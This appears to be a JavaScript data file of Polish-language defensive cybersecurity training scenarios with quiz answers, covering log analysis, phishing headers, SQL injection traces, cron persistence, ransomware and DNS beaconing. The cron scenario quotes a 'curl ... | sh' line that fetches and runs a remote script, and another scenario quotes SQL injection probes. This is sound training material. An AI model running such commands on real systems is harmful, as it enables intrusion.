"use strict";
// Scenariusze krok po kroku (write-upy). Wszystkie dane są wymyślone: adresy z zakresów dokumentacyjnych, domeny example, klucze nieprawdziwe.
TXT("scen-ssh","Scenariusz: ataki na SSH w logu","Średni",30,"Analiza fragmentu dziennika logowań: skąd, ile razy i co zrobić.",
["czytanie auth.log","rozpoznanie brute force","reakcja obronna"],
[["Materiał","Fragment dziennika serwera ćwiczebnego (dane wymyślone):<br><code>Failed password for root from 203.0.113.50</code> x 40 w ciągu 2 minut,<br><code>Failed password for admin from 203.0.113.50</code> x 25,<br><code>Accepted password for anna from 192.0.2.30</code> x 1.","Wiele nieudanych prób z jednego adresu w krótkim czasie wygląda na zgadywanie haseł.",[
 ["Ile nieudanych prób wykonał adres 203.0.113.50 (suma z materiału)?","65","40 + 25 = 65."],
 ["Jak nazywa się ten typ ataku (dwa słowa po angielsku, np. brute ...)?",["brute force","bruteforce"],"Masowe zgadywanie haseł."],
 ["Czy wpis Accepted dla anny od razu oznacza włamanie? Odpisz tak lub nie.",["nie"],"Sam udany login z innego adresu to tylko sygnał do sprawdzenia, czy to jej zwykły adres."]]],
 ["Reakcja","Obrona: zablokuj adres na zaporze, wyłącz logowanie roota po SSH, przejdź na klucze, rozważ fail2ban. Zbadaj, czy nie było udanego logowania z adresu atakującego.","grep 'Accepted' auth.log | grep 203.0.113.50",[
 ["Które konto warto zablokować dla logowania przez SSH jako pierwsze (nazwa konta)?","root","Konto roota jest najczęstszym celem."],
 ["Czym zastąpisz hasła przy SSH (dwa słowa: klucze ...)?",["klucze ssh","klucze"],"Klucze zamiast haseł."],
 ["Jak nazywa się popularne narzędzie, które po wielu błędnych logowaniach blokuje adres?","fail2ban","fail2ban."]]]]);

TXT("scen-naglowki","Scenariusz: nagłówki podejrzanego e-maila","Średni",30,"Czytanie nagłówków wiadomości: nadawca, Reply-To, SPF, DKIM, DMARC.",
["From a Reply-To","wyniki SPF/DKIM/DMARC","decyzja i zgłoszenie"],
[["Materiał","Wiadomość (wymyślona): <code>From: Dział HR &lt;hr@firma-example.pl&gt;</code>, <code>Reply-To: wyplaty@dostawca-example.net</code>, <code>Authentication-Results: spf=fail; dkim=none; dmarc=fail</code>. Treść: \"Pilnie zaktualizuj dane do wypłaty, kliknij link\".","Niezgodny Reply-To i trzy porażki uwierzytelniania to mocne sygnały.",[
 ["Na jaki adres trafiłaby odpowiedź na tę wiadomość?","wyplaty@dostawca-example.net","Odpowiedź idzie na Reply-To, a nie na From."],
 ["Ile z trzech mechanizmów (SPF, DKIM, DMARC) nie przeszło pomyślnie?","3","spf=fail, dkim=none, dmarc=fail."],
 ["Jaka emocja jest tu wykorzystywana (jedno słowo: pośpiech lub ...)?",["pilność","pilnosc","pośpiech","pospiech","presja"],"Presja czasu to klasyka socjotechniki."]]],
 ["Decyzja","Nie klikaj w link. Zgłoś wiadomość do działu bezpieczeństwa. Jeśli ktoś już kliknął i wpisał hasło, zmień hasło i zgłoś incydent.","Zgłoszenie zajmuje minutę, a szkoda po kliknięciu może trwać miesiące.",[
 ["Co zrobisz z linkiem w wiadomości (jedno słowo: klikasz czy nie)?",["nie klikam","nie","nieklikam"],"Nie klikamy w linki z podejrzanych wiadomości."],
 ["Komu zgłaszasz taką wiadomość (np. dział ...)?",["bezpieczeństwa","bezpieczenstwa","it","dział bezpieczeństwa","dzial bezpieczenstwa"],"Zgłoś do działu bezpieczeństwa lub IT."]]]]);

TXT("scen-sqli","Scenariusz: ślady wstrzyknięcia SQL w logu","Zaawansowany",35,"Rozpoznanie wzorców ataku w logu WWW i właściwa poprawka kodu (zapytania parametryzowane).",
["wzorce w URL","skutki","poprawka w kodzie"],
[["Materiał","Wpisy z logu (wymyślone): <code>GET /produkty?id=5</code>, <code>GET /produkty?id=5'</code> (500), <code>GET /produkty?id=5%20OR%201=1</code> (200, bardzo duża odpowiedź).","Pojedynczy apostrof powodujący błąd serwera to klasyczny sygnał sprawdzania podatności.",[
 ["Jaki kod HTTP zwrócił serwer na zapytanie z apostrofem?","500","Błąd serwera zdradza, że wejście trafiło do zapytania."],
 ["Czemu odpowiedź na <code>OR 1=1</code> była duża? Wpisz jedno słowo: zwróciło wszystkie ...",["rekordy","wiersze","dane"],"Warunek zawsze prawdziwy zwraca wszystkie wiersze."],
 ["Czy takie wpisy w logu dowodzą, że aplikacja jest podatna? Odpisz tak lub nie.",["nie"],"Dowodzą próby; podatność potwierdza dopiero zachowanie aplikacji, tu duża odpowiedź jest mocną wskazówką."]]],
 ["Poprawka","Najważniejsza obrona to zapytania parametryzowane (prepared statements), walidacja wejścia i konto bazy z minimalnymi prawami. Nie łatamy tego filtrowaniem apostrofów.","SELECT * FROM produkty WHERE id = ?",[
 ["Jak po polsku lub angielsku nazywa się podstawowa poprawka: zapytania ...?",["parametryzowane","parametryzowane zapytania","prepared statements","prepared"],"Zapytania parametryzowane oddzielają dane od kodu SQL."],
 ["Jakie prawa powinno mieć konto bazy używane przez aplikację (jedno słowo: minimalne lub ...)?",["minimalne","najmniejsze","ograniczone"],"Zasada najmniejszych uprawnień."]]]]);

TXT("scen-cron","Scenariusz: utrwalenie przez cron","Zaawansowany",30,"Wykrywanie podejrzanego zadania okresowego na serwerze po włamaniu.",
["crontab","podejrzane polecenia","usuwanie i dochodzenie"],
[["Materiał","W crontabie użytkownika www znaleziono (wymyślone): <code>*/5 * * * * curl -s http://198.51.100.99/x.sh | sh</code>.","Zadanie co 5 minut pobiera i uruchamia skrypt z obcego adresu.",[
 ["Co ile minut uruchamia się to zadanie?","5","*/5 oznacza co 5 minut."],
 ["Jakie polecenie pobiera skrypt z internetu w tej linii?","curl","curl pobiera, sh wykonuje."],
 ["Co jest najgroźniejsze w schemacie curl | sh (jedno słowo: wykonuje ... kod)?",["obcy","zdalny","nieznany","cudzy"],"Uruchamiany jest kod, którego nie przeczytałeś."]]],
 ["Reakcja","Najpierw zabezpiecz dowody (kopia crontabu, logi), potem usuń zadanie, zmień dane dostępowe konta i sprawdź, jak napastnik dostał się do serwera.","crontab -l -u www",[
 ["Co robisz najpierw: kopiujesz dowody czy kasujesz zadanie? Odpisz: dowody lub kasuję.",["dowody","kopiuję dowody","kopiuje dowody"],"Usunięcie śladów utrudni ustalenie przyczyny."],
 ["Którym poleceniem wypiszesz crontab użytkownika (dwa słowa: crontab i opcja)?",["crontab -l","crontab -l -u www"],"-l wypisuje listę zadań."]]]]);

TXT("scen-git","Scenariusz: klucz w repozytorium Git","Średni",25,"Co zrobić, gdy sekret trafił do historii repozytorium.",
["sekret w historii","rotacja","zapobieganie"],
[["Materiał","Programista wypchnął do publicznego repozytorium plik z kluczem API (nieprawdziwym w tym ćwiczeniu). Po kilku minutach plik usunął kolejnym commitem.","Usunięcie pliku nie usuwa go z historii: każdy może zobaczyć starszy commit.",[
 ["Czy usunięcie pliku nowym commitem usuwa klucz z historii? Odpisz tak lub nie.",["nie"],"Historia zachowuje starsze wersje."],
 ["Co trzeba zrobić z kluczem w pierwszej kolejności (jedno słowo: wymienić, czyli ...)?",["unieważnić","uniewaznic","zrotować","zrotowac","wymienić","wymienic","rotacja"],"Klucz uznajemy za ujawniony i wymieniamy."]]],
 ["Zapobieganie","Używaj zmiennych środowiskowych lub menedżera sekretów, pliku .gitignore dla plików konfiguracyjnych i skanerów sekretów w CI.","echo .env >> .gitignore",[
 ["Do którego pliku dopisujesz nazwy plików, których Git ma nie śledzić?",".gitignore","Plik .gitignore."],
 ["Gdzie lepiej trzymać klucze niż w kodzie (zmienne ...)?",["środowiskowe","srodowiskowe","środowiskowe lub menedżer sekretów"],"Zmienne środowiskowe albo menedżer sekretów."]]]]);

TXT("scen-ransomware","Scenariusz: pierwsza godzina po ransomware","Zaawansowany",35,"Plan reakcji: odizolować, zabezpieczyć, zgłosić, nie płacić pochopnie.",
["izolacja","komunikacja","odtwarzanie z kopii"],
[["Materiał","Rano kilka komputerów w biurze (wymyślonej firmy) pokazuje komunikat o zaszyfrowanych plikach i żądanie okupu.","Najpierw ogranicz rozprzestrzenianie, potem zbieraj informacje.",[
 ["Co robisz z zainfekowanym komputerem w sieci: odłączasz od sieci czy wyłączasz zasilanie? Wybierz: odłączam od sieci lub wyłączam.",["odłączam od sieci","odlaczam od sieci","odłączam","odlaczam"],"Odłączenie od sieci zatrzymuje rozprzestrzenianie i zachowuje pamięć do analizy."],
 ["Jak nazywa się zapis ostatniej wersji danych, z której odtworzysz pliki (jedno słowo)?",["kopia","backup","kopia zapasowa"],"Sprawne kopie zapasowe są najlepszą obroną."]]],
 ["Zgłoszenie","Powiadom kierownictwo i dział bezpieczeństwa. Jeśli doszło do naruszenia danych osobowych, administrator zgłasza je organowi nadzorczemu w ciągu 72 godzin od stwierdzenia (RODO art. 33). Zweryfikuj aktualne wymogi z prawnikiem.","Zgłoszenie do organu nadzorczego dotyczy naruszeń danych osobowych.",[
 ["W ilu godzinach od stwierdzenia naruszenia zgłasza się je organowi nadzorczemu (liczba)?","72","RODO art. 33."],
 ["Jak nazywa się zasada, że kopie zapasowe trzymamy też poza siecią (offline lub ...)?",["offline","odłączone","poza siecią","poza siecia"],"Kopie offline nie zostaną zaszyfrowane razem z siecią."]]]]);

TXT("scen-dns","Scenariusz: nietypowy ruch DNS","Zaawansowany",30,"Rozpoznawanie regularnych zapytań DNS (beaconing) w wymyślonych logach.",
["regularność","długie nazwy","wnioski"],
[["Materiał","Komputer w sieci co 60 sekund pyta o losowe nazwy typu <code>x7k2q9.zlosliwa-example.net</code> i dostaje pojedyncze odpowiedzi.","Regularny odstęp między zapytaniami do nietypowej domeny to cecha komunikacji automatu.",[
 ["Jak nazywa się regularne meldowanie się malware do serwera (po angielsku, np. be...)?",["beaconing","beacon"],"Beaconing."],
 ["Co ile sekund pojawia się zapytanie w materiale?","60","Co minutę."],
 ["Czy człowiek przeglądający strony generowałby tak równe odstępy? Odpisz tak lub nie.",["nie"],"Ruch człowieka jest nieregularny."]]],
 ["Reakcja","Zablokuj domenę na serwerze DNS, odizoluj komputer, sprawdź inne komputery, które pytały o tę samą domenę.","Szukaj tej samej domeny w logach innych stacji.",[
 ["Co robisz z komputerem wysyłającym takie zapytania: izolujesz czy ignorujesz? Wybierz: izoluję lub ignoruję.",["izoluję","izoluje"],"Izolacja ogranicza szkody."],
 ["Gdzie blokujesz złośliwą domenę (jedno słowo: serwer ...)?",["dns"],"Blokada na serwerze DNS."]]]]);

TXT("scen-chmura","Scenariusz: publiczny zasobnik w chmurze","Średni",25,"Błędna konfiguracja udostępnienia danych w chmurze i jej naprawa.",
["publiczny dostęp","najmniejsze uprawnienia","monitoring"],
[["Materiał","Zasobnik (bucket) z kopiami faktur firmy ćwiczebnej ma ustawiony dostęp publiczny. Każdy, kto zna adres, może pobrać pliki.","To jedna z najczęstszych przyczyn wycieków z chmury.",[
 ["Co ustawisz dla zasobnika zamiast dostępu publicznego (dostęp ...)?",["prywatny","zablokowany","ograniczony"],"Domyślnie prywatny, uprawnienia nadajesz wąsko."],
 ["Jak nazywa się zasada dawania tylko niezbędnych uprawnień (najmniejsze ...)?",["uprawnienia","uprawnień","uprawnienie"],"Zasada najmniejszych uprawnień."],
 ["Co włączysz, by wiedzieć, kto pobierał pliki (dzienniki ...)?",["dostępu","dostepu","audytu","dziennik dostępu"],"Dziennik dostępu i audytu."]]]]);
